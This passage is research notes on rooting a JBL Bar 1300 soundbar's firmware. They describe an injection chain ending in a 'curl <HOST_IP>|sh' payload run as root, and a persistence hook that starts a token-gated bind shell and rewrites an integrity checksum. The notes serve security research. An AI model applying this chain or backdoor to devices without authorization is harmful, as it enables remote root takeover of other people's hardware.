# JBL Bar 1300X — Firmware Research Notes

**Target:** JBL Bar 1300 (`JBL BAR 1300`, product PID `208b`, project `MT8518_HARMANBAR`)
**Tested firmware:** `25.52.31.80.00` (release date `20251224`)
**Older extracted firmware also referenced:** `23.16.21.80.00`
**Companion document:** [`ACCESS-GUIDE.md`](ACCESS-GUIDE.md)
**Research date:** 2026-11/12; final root/persistence work 2026-12-17.

> This document is the consolidated firmware reference: hardware/software layout, IPC and API architecture, notable behaviors found, patches/checksums, persistence mechanics, interface surfaces that were tested and found dead or latent, and corrections to earlier research notes.

---

## 1. Scope and methodology

Work combined:

- Extraction and analysis of firmware `25.52.31.80.00` and `23.16.21.80.00`.
- Static reverse engineering with IDA and Ghidra/REA of `setup-wamp`, `system-manager`, `rootApp`, `audio-ui`, `a01controller`, `usbPlayer`, `analytics.exe`, `libnativelib.so`, and related binaries.
- Live probing of the speaker on the LAN (`<SPEAKER_IP>`) over mTLS HTTPS, unauthenticated HTTPS CGI (`:4443`), AirPlay, Cast, mDNS, BLE setup mode (after factory reset), and USB.
- End-to-end use, state restoration, reboot testing, and persistence verification.

---

## 2. Device identity and firmware inventory

| Item | Value |
|---|---|
| Product name | `JBL BAR 1300` |
| PID | `208b` |
| Project / priv_prj | `MT8518_HARMANBAR` |
| Firmware | `25.52.31.80.00` |
| Release date | `20251224` (2025-12-24) |
| one_os_ver | `3.0` |
| hm_cast_ver | `6.04.00` |
| AirPlay SDK | `airplay2-sdk` `2.0.11`; `/info` reports `Server: AirTunes/366.0` |
| Serial number | `<SERIAL>` |
| Device UUID (from license) | `<DEVICE_UUID>` |
| Linkplay UUID (from `getStatusEx`) | `<LINKPLAY_UUID>` |
| wlan0 MAC | `<WLAN_MAC>` |
| Secondary MAC (BT/other) | `<BT_MAC>` |
| Hostname | `audiocast_<suffix>` |
| SoC | MediaTek MT8518 / `MT8518B P1 board` (DT machine model) |
| CPU | ARMv7 hard-float (EABI5, VFP) |
| Kernel | Linux `5.4.86`, `#1 SMP PREEMPT Wed Dec 24 07:53:42 UTC 2025` |
| Toolchain in kernel build | `arm-poky-linux-gnueabi-gcc` (GCC 11.3.0, binutils 2.38) |
| Userspace libc | glibc `2.35` |
| OS | Yocto-based Linux, systemd |

Device discovery/identity endpoints:

- AirPlay mDNS `_airplay._tcp` and `_raop._tcp` advertise `JBL BAR 1300` at port 7000 with `audiocast_<suffix>.local` / `<SPEAKER_IP>`.
- `getDeviceInfo` returns firmware, `pid`, `uuid`, `name`, `serial_number`, MACs, region, etc.
- `getStatusEx` returns the legacy status blob, including `project`, `priv_prj`, `firmware`, `Release`, `name_ver`, `group`, `uuid` (Linkplay ID), `MAC`, `date`/`time`, `apcli0`, `ra0`, etc.

---

## 3. Hardware, kernel, filesystem, and partition layout

- **Root filesystem:** `/dev/mmcblk0p9`, ext4.
  - Mounted **read-only**.
  - `mount -o remount,rw /` fails with a write-protected error. No reliable rootfs persistence.
- **Persistent data partition:** `/dev/mmcblk0p14` mounted at `/data`.
  - ~574 MiB filesystem, roughly 45% used on the test unit.
  - Writable and survives reboots/factory operations.
- **`/tmp` and `/run`:** tmpfs (about 245 MiB and 98 MiB respectively on the test unit). Cleared on reboot.
- **`/ota` and related update storage:** exists on the system; OTA/update scripts/logs are visible.
- **Timezone plumbing:**
  - `/etc/localtime` is a symlink to `/data/localtime`.
  - `/data/localtime` is normally a symlink into `/usr/share/zoneinfo/<zone>` (e.g., `Region/CityA`, later `Region/CityB` after Google Cast changed it).
  - `/data/localtime.bak` holds a previous/backup timezone symlink.
  - `/data/share/chrome/localtime` is a separate symlink used by the Chrome/Cast side.
  - `/etc/timezone` contained `Universal` on the live unit.
- **Integrity/sys_mirror:**
  - `/data/product_group/sys_mirror/` mirrors boot-time/product scripts and data.
  - `/data/product_group/sys_mirror/std_sys_mirror.md5` records expected MD5s, including line 13:
    `a0cbe578e5a7ba49f21f6ed1c6ba7698  /data/product_group/sys_mirror/etc/pm.sh` (original).
  - `/data/product_group/hw_flag_detect_done` marks product configuration detection complete; while present, `load_product_config_4_oneimage.sh` does not re-extract sys_mirror.
- **AirPlay data:**
  - `/data/apple/airplay.plist` (regenerates after factory provisioning; ~536 bytes).
  - `/data/.airplay/` (pairing data; empty after `do_prepare_provision.sh` clears it).
- **Device log helper files of interest:**
  - `/data/etc/remote-debugging/customer_info.txt` is read by `uploadDeviceLog` handling.
  - `/data/uploadDeviceLogEndpoint.txt` and `/data/uploadDeviceLogApikey.txt` override the upload endpoint/API key if present.
  - `/data/adb_enable` controls whether `uploadDeviceLog.sh` runs in `dev` or `prod` mode, and is also tied to ADB/USB device-mode setup.
  - `/data/tmp/system_bootup.log`, `/data/syslog.log` (sometimes absent), `/data/tmp/power-manager/sw_reboot_file`.

### Target utilities and runtime capabilities

Installed/available: `/bin/bash` (3.2), `/usr/bin/curl`, `/usr/bin/openssl`, busybox, coreutils/procps tools (`readlink`, `pkill`, `killall`, `pidof`, `md5sum`, `sed`, `awk`, `grep`, `cp`, `mv`, `chmod`, `mkdir`, `sleep`, `ln`, `cat`, `dd`, `top`, `netstat`, `journalctl`, `systemctl`), plus vendor tools (`localSendSocket`, `test-wamp-client`, `hmsectool`, `wpa_cli`).

Not present / limited on target: no Python, Perl, base64, `timeout`, `tcpsvd`, `httpd`, `telnetd`, `sshd`, `socat`; busybox `nc` is client-only (no listen mode); no external SSH/telnet/ADB daemon.

The bundled `curl` supports protocols `file ftp ftps http https ipfs ipns`; curl with a bare numeric IP defaults to HTTP on port 80.

---

## 4. Boot, systemd, process management, and WAMP

### Boot/service architecture

- `systemd` is PID 1. `system-manager.service` is a long-running unit whose main process is `/bin/sh /bin/system_manager_bootup.sh > ttyS0`, with `/usr/bin/system-manager` as a child; the service cgroup also contains:
  - `bonefish` (WAMP router)
  - `setup-wamp`
  - `audio-ui`
  - `peripheral-interface`
  - `dsp-client`
  - `connection-manager`
  - `music-source-manager`
  - `bluetooth-wamp`
  - `hm-ota`
  - `usbPlayer`
  - `power-manager`
  - `user-cfg`
- Separate/root-or-service processes observed:
  - `lighttpd` (root; 80/443/4443)
  - `airplay` (root; 7000)
  - `AlexaApp` (5389)
  - `a01controller` (49152, 59152)
  - `tidal_connect` (2019)
  - `MRMApp` (55442, 55443; Spotify/mediarenderer)
  - `cast_sample_app` (castUser; 8008/8009/8443/10001)
  - `linkplay_wamp`, `linkplay_bonjour`
- `system_manager_bootup.sh` waits for `wpa_supplicant` and `/data/product_group/hw_flag_detect_done`, starts `lighttpd`, runs `/usr/bin/system-manager` in the foreground, then waits on `alsa_looper.sh`. Because `/usr/bin/system-manager` remains in the foreground, the service cgroup stays alive.
- Boot journal shows `/etc/pm.sh` executed with arguments 5/7/8 during the system-manager boot sequence. Power-manager also uses `/etc/pm.sh` on power transitions.
  - `/etc/pm.sh` is a symlink to `/data/product_group/sys_mirror/etc/pm.sh`.
  - This script is the persistence hook used by the procedure/access package.
- Kernel watchdog: periodic `[wdtk] kick watchdog` messages every ~20 seconds.

### WAMP broker (bonefish)

- `bonefish -r default -t 9999 -w 9998 -i 127.0.0.1 -d`
- Bound to loopback only (`127.0.0.1:9998/9999`), not reachable from the LAN; firewall also blocks those ports.
- WAMP URIs observed in logs/source:
  - `com.harman.timezoneSet`
  - `com.harman.setup.timezoneSet`
  - `com.harman.aui.reboot`
  - `com.harman.reboot` (system-manager)
  - `com.harman.power.powerModeSet`
  - `com.harman.ready.<service>`
  - `com.harman.system.hwReset`
  - `com.harman.system.updateBootup`
  - `com.harman.PeriIO.NotifySysState`
  - `com.harman.PeriIO.DSPStateChange`
- WAMP calls with callbacks/timeouts are used by `setup-wamp`. `RestfulWamp::ComandsTimeOut()` and `ComandsDelayTimeOut()` contain paths that call `RestfulWamp::OnRebootSystem()` if the timeout/error flag is set. A successful `setAP2Reprovision` arms the 5-second `ResetComandsTimer(5, 1)` timer via `RestfulWamp::OnSetAP2Reprovision(0)`.

### Reboot plumbing

- `SetupWamp::OnRebootSystem()` (exported at `0xaa3b8`) sends WAMP call `com.harman.aui.reboot`.
- `SetupWamp::RestfulWamp::OnRebootSystem()` (`0x194354`) and `SetupWamp::BleWamp::OnRebootSystem()` (`0x140028`) wrap/dispatch to it.
- `audio-ui` handles `com.harman.aui.reboot` (`wamp_on_SysReboot`) and initiates system reset:
  - Logs observed:
    ```text
    [SetupWamp::RestfulWamp::ComandsTimeOut():807] Time out.
    bonefish: call ... com.harman.aui.reboot ...
    audio-ui: wamp_on_SysReboot : line 4336
    bonefish: call ... com.harman.system.hwReset ...
    peripheral-interface: wamp_inforMCUForceReboot : line 822 rebootType:0
    ```
- `/usr/sbin/podium_reboot.sh` exists as a separate reboot helper:
  - Touches `/data/tmp/power-manager/sw_reboot_file`, syncs, sleeps 5, runs `reboot -f`.
  - Referenced by GATT notify handlers (advertiser/client/scanner/server) as a watchdog/BT-crash workaround, not exposed over Wi-Fi API directly.
  - Its marker file had an old timestamp during our mTLS-triggered reboots, so those reboots came from the audio-ui/WAMP path, not `podium_reboot.sh`.
- `getPowerState`/`setPowerState` eventually drive `com.harman.power.powerModeSet` with modes `poweron_done`, `poweroff_done`, `off_charge_done`; these are power/standby transitions, not a reboot command.
- `setFactoryRestore`/`restoreToDefault` trigger factory reset; unsafe for remote procedure state and would clear provisioning/network configuration.

---

## 5. Network services, ports, and firewall

Live listening sockets observed on the rooted target:

| Port | Protocol / service | User | Notes |
|---|---|---|---|
| 80 | lighttpd HTTP | root | iptables-dropped on `wlan0`/`eth0`; classic Linkplay HTTP API not directly reachable from LAN |
| 443 | lighttpd HTTPS, mTLS | root | proxies `/httpapi.asp` to `setup-wamp`; requires client certificate |
| 4443 | lighttpd HTTPS, no client cert | root | CGI binaries run as root; limited command table |
| 7000 | AirPlay receiver (IPv4/IPv6) | root | `/usr/bin/airplay`; HTTP `/info` bplist; mDNS `_airplay._tcp` / `_raop._tcp` |
| 2019 | Tidal Connect | root | Tidal local API |
| 5389 | AlexaApp | root | UPnP/NAT-PMP style port |
| 8008, 8009, 8443, 10001 | cast_sample_app | castUser | Google Cast receiver |
| 49152, 59152 | a01controller | root | UPnP/DLNA media renderer |
| 55442, 55443 | MRMApp | root | Spotify/media renderer |
| 9998, 9999 | bonefish WAMP | root | bound `127.0.0.1` only |
| 12345 | `jbl_rootd` | root | added by this access package; not vendor firmware |
| 22, 23, 5555 | — | — | no SSH/telnet/ADB listener on retail |
| 8899 | UART passthrough | — | not listening |

Firewall observations:

- Default `INPUT` policy is DROP, with a baseline early `-A INPUT -j ACCEPT` and specific drops:
  - TCP 80 on `wlan0` and `eth0`
  - port 21, port 111
  - WAMP 9998/9999
  - some high cast/debug ports (10998/10999, 9998/9999)
- Baseline accepts general LAN traffic after the early exceptions, so a new TCP listener such as 12345 is reachable on the LAN.
- The firewall is managed by the firmware's firewall script/iptables rules; no rule blocks outbound traffic from target to host.

---

## 6. Authentication model

### Port 443 mTLS API

- Requires a client certificate.
- The JBL One app ships a client identity (`alice.p12` in app assets; password generated by `libnativelib.so` native code `Java_com_harman_nativelib_NativeLib_getDecryptStringFromByIndex(..., 8)`).
- The working client identity used in `client.pem` / the embedded tool cert is a generic Linkplay client identity:
  - Subject: `C=US, ST=Some-State, O=Linkplay, OU=Linkplay, emailAddress=harman@linkplay.com`
  - Issuer: same (self-signed)
  - Validity: `May 12 2020` – `Sep 27 2047`
  - Serial: `01`
  - Contains RSA private key + certificate; accepted by the speaker over TLS 1.2/1.3 mTLS.
- A comparable client identity is publicly distributed in `MrBearPresident/JBL_Soundbar` under MIT for local control of JBL/Linkplay soundbars; other APKs also ship the client p12. The identity is device-independent.
- Earlier notes describe the app's `alice.p12` certificate as chaining to `oneappca` CA; either identity works for local API access, and the embedded `client.pem` is the one used by this access package.

### Port 4443 unauthenticated HTTPS CGI

- lighttpd serves CGI binaries from `/usr/bin/cgi-bin` without client certificates:
  `SmartthingsError.cgi`, `authcode.cgi`, `events.cgi`, `favorites.cgi`, `info.cgi`, `playback.cgi`, `playbackUri.cgi`, `status.cgi`, `volume.cgi`.
- CGI binaries run as root.
- Observed endpoints/behavior:
  - `/authcode` → `{"token":"ZmFrZSB0b2tlbg=="}` (fake token)
  - `/favorites` → `{}`
  - `/volume?Set` with `{"volume":51}` → `{}`
  - `/status`, `/info`, `/playbackUri` hung or returned WAMP errors in earlier tests.
- `status.cgi` imports `system`/`popen`, but the `my_system` wrapper was dead code/no reachable command execution found. No shell primitive was found in the CGI table.

### Client WebSocket transport

The JBL One app has a newer `OneWsSession` (`ws(s)://<ip>:8080`) and request classes such as `rebootDevice` (`RebootDeviceReq`). On this Bar 1300X firmware:

- `getFeatureSupport` does **not** list `websocket_connect`.
- Target port 8080 is closed (no listener).
- No firmware binary contains the literal `rebootDevice` string.
- Therefore the app's WebSocket-only reboot path is not available on this model/firmware; local control uses mTLS HTTP API.

---

## 7. HTTP API and setup-wamp architecture

`setup-wamp` (running as root, managed in the `system-manager.service` cgroup) registers a large table of `ResetfulCommand` handlers via `ResetfulCommand::RegisterHandleFunc` / `RegisterEncodeFunc`. Commands are dispatched from `/httpapi.asp` (mTLS port 443) and, where allowed, WAMP wrappers.

Representative command groups observed in the binary/registration table:

- **Setup / network:** `getDeviceInfo`, `getApList`, `wlanGetApListEx`, `wlanConnectApEx`, `setWifiNetwork`, `getFeatureSupport`, `setAuthStart`, `setAuthResult`, `setAuthCancel`, `wlanState`.
- **Device control:** `getDeviceName`, `setDeviceName`, `getPowerState`, `setPowerState`, `getMediaSource`, `setMediaSource`, `getMediaSourceStatus`, `setSleepTimer`, `getSleepTimer`, `setAutoPowerOffTimer`, `getAutoPowerOffTimer`, `getBatteryStatus`, `setVolumeLevel`, `getVolumeLevel`, `setSmartButtonConfig`, `getSmartButtonConfig`, `triggerSmartButton`, `getWifiHistory`, `deleteWifiHistory`, `sendAppController`, `setBluetoothConfig`, `getBluetoothConfig`, `setFeedbackToneConfig`, `getFeedbackToneConfig`, `previewSoundscape`, `cancelSoundscape`, `setBatterySavingMode`, `getBatterySavingMode`, `getRearSpeakerStatus`, `setPersonalListeningMode`, `getPersonalListeningMode`, `setSmartMode`, `getSmartMode`, `setFactoryRestore`, `restoreToDefault`, `setIRLearn`, etc.
- **System settings:** `getSysSetting`, `setSysSetting`, `setWifiCountryCode`, `getWifiCountryCode`.
- **AirPlay provisioning:** `setAP2Reprovision`, `setAPReprovision`.
- **Audio:** `getEQ`, `setEQ`, `setAtmosConfig`, `getAtmosConfig`, `setAtmosLevel`, `getAtmosLevel`, `setCalibration`, `cancelCalibration`, `getCalibrationState`, `setSmartSoundState`, `setAudioSync`, `getAudioSync`, `setSurroundLevel`, `getSurroundInfo`, `getRearSpeakerVolume`, `setRearSpeakerVolume`, etc.
- **Cast:** `setCastGroup`, `destroyCastGroup`, `getGroupInfo`, `renameGroup`, etc.
- **Debug / diagnostics:** `setDebugMode`, `getDebugMode`, `debugUpnp`, `debugHttps`, `getSpeakerOnOffInfo`, `uploadDeviceLog`.
- **PartyBox/Hotel/Auracast/C4A/customer:** various model-specific commands.
- Unknown commands (or legacy commands) can be forwarded to `rootApp` via the old request path.

Legacy/rootApp-facing behavior observed:

- `getStatusEx`: responds via the old API; returns `uuid`/`upnp_uuid` derived from Linkplay identity (`<LINKPLAY_UUID>`), not the license UUID; `time` values appeared to be UTC even while `/data/localtime` was set to Region/CityB.
- `getDeviceInfo`: returns the license-backed UUID (`<DEVICE_UUID>`), name, firmware, serial, MACs, country.
- Old Linkplay remote-command endpoints (`setNetworkEx`, `getsyslog`, `factory_cxdish`, etc.) were not present/effective on this firmware; `getStatusEx` format-string observations were fixed.
- Some earlier reports listed `setSysSetting`, `uploadDeviceLog`, etc. as "unknown" over HTTP: those results were from limited command probing before the `setup-wamp` command table was fully exercised. Later decompilation and live testing proved they are active and usable (see §8).

---

## 8. Notable behaviors and access flow (code-level)

### 8.1 `setAP2Reprovision` file write behavior

**Function:** `ResetfulCommand::HandleSetAP2Reprovision` (EA `0x17233c` in `setup-wamp`).

Input JSON fields:

```json
{"token":"<base64>","uuid":"<8-byte key string>","checksum":"","tokenid":"UTC0"}
```

Behavior (from decompilation and live validation):

1. Parses JSON fields; requires `uuid` and `token`.
2. Base64-decodes `token`.
3. Decrypts it with OpenSSL EVP **DES-ECB**, key derived from the 8-byte `uuid` string, PKCS#7 padding.
4. If `checksum` is empty, **skips MD5/SHA verification**. (Non-empty checksum path verifies a hash of the decrypted data; it was skipped by supplying empty string.)
5. Opens `/data/etc/license` and writes:
   ```text
   <uuid>\n
   <decrypted_data>\n
   <tokenid>\n
   ```
6. Runs `/etc/do_prepare_provision.sh` as root.
7. The original `/data/etc/license` is read by `getDeviceInfo` for the UUID; overwriting it with our TZif changed the reported UUID to `TZif2XXX\nYYYYYYYYYYY` until restoration.

`/etc/do_prepare_provision.sh` (215 bytes):

```sh
#!/bin/sh
rm -f /data/apple/airplay.plist
rm -rf /data/.airplay/
if [ -f "/data/etc/license.org" ]; then
    exit 0
else
    cp -f /data/etc/license /data/etc/license.org
fi
```

### 8.2 Timezone relative path handling and reboot timeout

**Functions:**

- `ResetfulCommand::HandleSetSysSetting` (EA `0x16ea0c`) — parses `{"timezone":{"name":"..."}}` and invokes the `SetupWamp` timezone handler.
- `SetupWamp::OnTimezoneSet` (EA `0xb1664`) — caches the name string, sends WAMP call `com.harman.timezoneSet` with `IANA-timezone`, and publishes `com.harman.setup.timezoneSet`.
- `system-manager` `TimezoneSetHandler::handleWampInvocation` — handles the WAMP call.

System-manager behavior observed/decompiled:

1. Builds `dest = /usr/share/zoneinfo/<name>` from the user-controlled name.
2. Requires `boost::filesystem::status(dest) > 1` (exists).
3. Removes `/data/localtime` and creates a symlink to `dest`.
4. Runs:
   ```c
   snprintf(command, 256, "timedatectl  set-timezone %s ", name);
   system(command);
   ```
   The argument is unquoted, which is a latent shell command execution if a valid existing path with shell metacharacters can be referenced. With normal system files, no suitable metacharacter path exists without another file-creation primitive.
5. Observed live effect: both `/data/localtime` and `/data/share/chrome/localtime` point to `/usr/share/zoneinfo/../../../data/etc/license`; `/data/localtime.bak` retains the previous timezone.

With `name = "../../../data/etc/license"` and a crafted TZif at that path, `/etc/localtime -> /data/localtime -> /usr/share/zoneinfo/../../../data/etc/license`. This relative path handling is the primary procedure primitive.

**Reboot trigger (decompilation + live tests, updated 2026-12-18):**

- `ResetfulCommand::HandleAirPlayCommand` (EA `0x172b28`) calls `SetupWamp::RestfulWamp::OnSetAP2Reprovision(result)` after `HandleSetAP2Reprovision`; success passes `0`, failure passes `1`.
- `OnSetAP2Reprovision(0)` (`0x1953b4`) calls `ResetComandsTimer(5, 1)` (`0x19522c`), scheduling a 5-second timer whose timeout callback `RestfulWamp::ComandsTimeOut` (`0x194380`) calls `OnRebootSystem()` because the reboot flag is set. That sends `com.harman.aui.reboot`; `audio-ui` logs `wamp_on_SysReboot`; MCU reset follows (`wamp_inforMCUForceReboot ... rebootType:0`).
- Live observation: a standalone successful `setAP2Reprovision` on the test unit rebooted roughly 15 s later. However, when `setSysSetting` immediately followed `setAP2Reprovision` (as in the original automated procedure), the first timer did not produce a reboot. Re-sending the same valid `setAP2Reprovision` after `setSysSetting`, then making no further API calls, reliably produced a reboot roughly 10–20 s later. The tool now performs this re-arm step automatically. The exact interaction with the timezone WAMP flow was not isolated.
- Historical timeout trace still observed in early testing:
  ```text
  setup-wamp[1555]: [SetupWamp::RestfulWamp::ComandsTimeOut():807] Time out.
  bonefish[664]: call ... com.harman.aui.reboot
  audio-ui[704]: wamp_on_SysReboot : line 4336
  bonefish[664]: call ... com.harman.system.hwReset
  peripheral-interface[913]: wamp_inforMCUForceReboot : line 822 rebootType:0
  ```
- If the re-armed timer still does not restart the speaker, a manual power-cycle produces the same result.

Related timezone functions in `setup-wamp`:

- `UpdateTimezone(std::string const&, int)` (EA `0xe4ba8`) does `setenv("TZ", name, 1); tzset(); localtime(...); mktime(...); clock_settime(...)`.
- Its only call site is `BleCommand::HandleSetupReqCommand` case 4109 (BLE timezone setup), not an HTTP-exposed path. This explains why `setup-wamp` cannot be made to reload timezone via the HTTP API.

### 8.3 `uploadDeviceLog` `%Z` filename handling

**Function:** `ResetfulCommand::HandleUploadDeviceLogCommand` (EA `0x189df4`).

Flow from decompilation:

1. Reads `/data/etc/remote-debugging/customer_info.txt` into a JSON parser; attempts to read `customer_id` and `acc_type`.
2. Validates these with regex `^[a-zA-Z0-9_]+$`; on failure substitutes the wlan0 MAC (with `:` removed) and/or `"default"`.
3. Reads `/sys/class/net/wlan0/address` and strips separators.
4. Builds a filename:
   ```text
   <customer_id>_<acc_type>_<wlan0mac>_<serial_or_id>_<YYYY-Mon-DD_HH-MM-SS>_<TZ_ABBR>.tgz
   ```
   Date/time parts use `time()` + `localtime_r()`; the timezone abbreviation comes from:
   ```c
   time_t zero = 0;
   localtime_r(&zero, &tp);
   strftime(s, 32, "%Z", &tp);
   ```
5. Sanitizes the filename:
   - byte `0x20` (space) → `_`
   - byte `0x3a` (`:`) → `-`
   - **Nothing else is filtered.**
6. Builds:
   ```text
   /usr/bin/uploadDeviceLog.sh '<filename>' "prod"
   ```
   or `"dev"` if `/data/adb_enable` exists.
7. Calls `system(command)`.
8. Sets internal success flag if shell exit status is 0; response JSON includes `"error_code":0,"file_name":"<filename>"` on success, or `{"error_code":1}` if the script failed. The setup-wamp journal always logs the generated command line once the handler reaches that point.

Our crafted TZif makes `strftime("%Z")` return:

```text
'&curl<TAB><HOST_IP>|sh;#
```

Resulting shell command (conceptually):

```sh
/usr/bin/uploadDeviceLog.sh '..._YYYY-Mon-DD_HH-MM-SS_'&curl	<HOST_IP>|sh;#.tgz' "prod"
```

- `&` backgrounds the upload script.
- `curl <HOST_IP>` requests `http://<HOST_IP>/` on port 80 (no scheme, no explicit port, no colon in the data).
- `|sh` executes the response as root.
- `#` comments out the trailing `.tgz' "prod"`.

Because the data uses TCP 80 and a numeric IP, no DNS or ARP spoofing is required. The original manual procedure used port 18080 (`...3232236218:18080...`); the colon sanitizer changed it to `3232236218-18080` and required a temporary DNS spoof/ARP poison to resolve that hostname to the access host. The generic tool removed that whole dependency.

`/usr/bin/uploadDeviceLog.sh` (target) details:

- Requires filename argument and optional device type (`dev`/`prod`).
- Creates `/tmp/devicelog/`, captures uptime, meminfo, dmesg, ps, df, top (`top -n5 -d1` takes ~5 s), wpa/cli logs, journal, state dumps via `localSendSocket`/`test-wamp-client`, appends package info into `/tmp/<filename>`.
- Gets an API key via `hmsectool` unless `/data/uploadDeviceLogApikey.txt` exists.
- Uploads with curl to the Harman OneCloud endpoint (or `/data/uploadDeviceLogEndpoint.txt` override); exit status is curl's result, returned as the script's exit code.
- Deletes `/tmp/devicelog/` and `/tmp/<filename>` afterward.

### 8.4 Glibc 2.35 TZ cache behavior (critical quirk)

Source-verified in glibc 2.35 `time/tzset.c`:

```c
static void
tzset_internal (int always)
{
  static int is_initialized;
  if (is_initialized && !always)
    return;
  is_initialized = 1;
  ...
}
```

`__tz_convert()` calls `tzset_internal(tp == &_tmbuf && use_localtime)`. `localtime_r()` passes the caller's `struct tm`, so `always` is 0. After the first call in the process, subsequent `localtime_r()` calls **never re-read `TZ` or `/etc/localtime`**.

Consequences:

- `setup-wamp`'s `uploadDeviceLog` uses `localtime_r()`, so once its TZ cache is initialized (at boot or first use), changing `/data/localtime` at runtime does not change `%Z`.
- `setup-wamp`'s only `tzset()` is inside `UpdateTimezone`, reachable only from BLE setup command 4109. There is no HTTP command that calls it.
- Therefore the procedure must reboot with `/data/localtime` already pointing to the crafted TZif so `setup-wamp` initializes with the supplied timezone. The re-armed AP2 timer provides this reboot automatically (with manual power-cycle fallback).
- Empirical confirmation: on a live process using target glibc, `localtime_r()` in a loop kept returning `EST` while `/data/localtime` was switched to `Asia/Tokyo`; changing `/data/localtime` before the process's first localtime call or after a process restart loads the new TZif.

### 8.5 TZif data construction

A minimal TZif v2 file is crafted so that the `setAP2Reprovision` writer's added newlines are harmless:

- `uuid = "TZif2XXX"` (8 bytes, used as DES key).
- Byte 0..4: `TZif2`.
- Byte 5..7: `XXX`; byte 8: `\n` inserted after the 8-byte uuid. Bytes 5..19 of the v2 header are reserved, so the newline at offset 8 and the `YYYY...` bytes occupying offsets 9..19 are ignored by glibc.
- Header counts: `isutcnt=0, isstdcnt=0, leapcnt=0, timecnt=0, typecnt=1, charcnt=len(abbr)+1`.
- One local time type: `gmtoff=0`, `isdst=0`, `desigidx=0`.
- Abbreviation bytes = data string; NUL-terminated; duplicated in both the v1 and v2 data blocks.
- v2 footer: newline (from license writer) + `tokenid` (`UTC0`) + final newline.
- The decrypted region is `file[9 : -(len(tokenid)+2)]`; encrypt with DES-ECB/PKCS7 using key `TZif2XXX`, base64 into `token`.

Abbreviation constraints:

- `strftime(s, 32, "%Z")` supports at most 31 bytes.
- Avoid space and colon because the handler sanitizes them. The generic data uses a TAB between `curl` and IP.
- Generic data `'&curl\t<IP>|sh;#` length = 12 + len(IPv4) → 25 bytes for `<HOST_IP>`, 27 bytes max for a 15-character IPv4.
- The crafted file used in tests was 158 bytes for this 25-byte abbreviation.

Note: Host glibc (2.42) may parse the TZif footer differently than the target (2.35) and display UTC for `%Z`; validate generated TZifs against the target or its glibc, not the host's.

---

## 9. Persistence, integrity, and filesystem state

- Rootfs is read-only; persistence is entirely in `/data`.
- `/etc/pm.sh` → `/data/product_group/sys_mirror/etc/pm.sh`.
  - Hook appended by the access package:
    ```sh
    [ -x /data/.jbl_persist/agent.sh ] && /data/.jbl_persist/agent.sh >/dev/null 2>&1 &
    ```
  - Backups: `/data/.jbl_persist/backup/pm.sh.orig`, `std_sys_mirror.md5.orig`.
  - `/data/product_group/sys_mirror/std_sys_mirror.md5` entry for pm.sh is updated to the modified file's MD5 so boot integrity checks remain consistent. On this firmware, original `pm.sh` was 1995 bytes; modified is 2080 bytes; modified MD5 `9d1a0014c504bad5c7fb6b881684c9c0`.
- `/data/product_group/hw_flag_detect_done` prevents sys_mirror re-extraction; do not delete it.
- `/data/.jbl_persist/jbl_rootd`: 2792-byte static ARM EABI5 hard-float binary, raw syscalls, no libc; reads `/data/.jbl_persist/token` and `/data/.jbl_persist/port`; listens on `0.0.0.0:<port>`; per connection reads a line, checks token, sends `Access denied\n` or `OK\n`, dups socket to stdin/stdout/stderr, execs `/bin/bash --norc --noprofile -i`. Parent process continues accepting; child exits on disconnect.
- `/data/.jbl_persist/agent.sh` (180 bytes): uses `/run/.jbl_agent.lock` as a single-instance lock, loops `jbl_rootd` restarts with 2 s sleep. It starts in the `system-manager.service` cgroup at boot and survives because system-manager remains running.
- `/data/.jbl_persist/token` (600) and `port` are written per access run.
- The procedure's temporary C2 loop uses `/run/.jbl1300x_stop`, `/run/.jbl1300x_out`, `/run/.jbl1300x_proof` and stops itself when signaled.
- Access package verification checks:
  - `id` returns `uid=0(root) gid=0(root)`
  - listener returns after a full reboot with fresh uptime
  - `/data/localtime`, `/data/share/chrome/localtime`, and `/data/etc/license` match pre-procedure state; original UUID is restored.

### Original-license and timezone backups

- `do_prepare_provision.sh` writes `/data/etc/license.org` from the original file before our overwrite (unless it already exists). The access package restores `/data/etc/license` from it.
- `/data/localtime.bak` holds the previous timezone symlink; the access package restores both `/data/localtime` and `/data/share/chrome/localtime` from it.
- The access package leaves `/data/etc/license.org` in place (a harmless original-license backup) and leaves `/data/localtime.bak` untouched.
- AirPlay pairing files (`/data/apple/airplay.plist`, `/data/.airplay/`) are cleared by `do_prepare_provision.sh` on every provisioning write.

---

## 10. Other interface surfaces, latent bugs, and dead ends

### 10.1 BLE setup service (after factory reset)

- Advertising data `DFFD`, connectable; service UUID `65786365-6c70-6f69-6e74-2e636f6d0000`.
- Characteristics `...0001` read, `...0002` write/notify, `...0003` write/notify.
- Frame format:
  ```text
  "PL" (0x50 0x4c)
  uint16 command (little-endian)
  uint16 JSON length (little-endian)
  JSON body
  ```
- Commands: `GET_AP_LIST=0x1007`, `SET_WIFI_NETWORK=0x1002`, `SetPowerState=0x1803`, etc.; responses `0x1018`/`0x1006` carry `wifisetup_result`.
- Only advertised in setup/factory-reset state; normal runtime has no usable BLE setup GATT interface on the tested unit.

### 10.2 `OnLocalConnectAp` / `OnConnectAp` SSID/PSK shell templates

- Decompiled `setup-wamp` code contains `wpa_cli` shell templates where SSID/PSK are hex-decoded and wrapped in single quotes:
  - `wpa_cli ... ssid '"%s"'`
  - `wpa_cli ... psk '"%s"'`
- The real wpa_cli is `/usr/sbin/wpa_cli`; an earlier `/usr/bin/wpa_cli` stub found during research was a local artifact, so the template remains latent in principle.
- However, the execution path is reached only on the connection-manager/local fallback error path. Prior BLE/SSID tests (`x';/sbin/reboot;'`, raw and hex forms) were inert because the WAMP `conn-wlan0` call returned normally; no confirmed command execution.
- Attempting to force the WAMP call to fail is a remaining research question; not used by the access package because the access flow is cleaner.

### 10.3 Analytics upload WAMP RPC

- `analytics.exe` exposes/uses a WAMP RPC (`com.harman.analyticsUpload`) that builds an `AnalyticsUploader.sh` system() command including a caller-supplied string.
- Gated by `/data/audio-ui/analytics/logs_enabled`; not reachable via the exposed HTTP API without additional access. No root command capability used.

### 10.4 Media/UPnP/Tidal/a01controller

- `a01controller` exposes UPnP/DLNA on 49152/59152; `MRMApp` on 55442/55443; `Tidal Connect` on 2019; `cast_sample_app` on Cast ports.
- Prior research tested UPnP/DLNA metadata, media URIs, Tidal, Cast, and DLNA surfaces. DLNA SOAP metadata caused a renderer restart once, but no root command capability. A raw-URL branch in the media player/Tidal path was examined but did not yield a reproducible root command path.

### 10.5 `usbPlayer` / ADB / USB

- `usbPlayer` (root) has a legacy `dfu-auto-command` handler:
  - scans `/mnt` for `dfu-auto-command`;
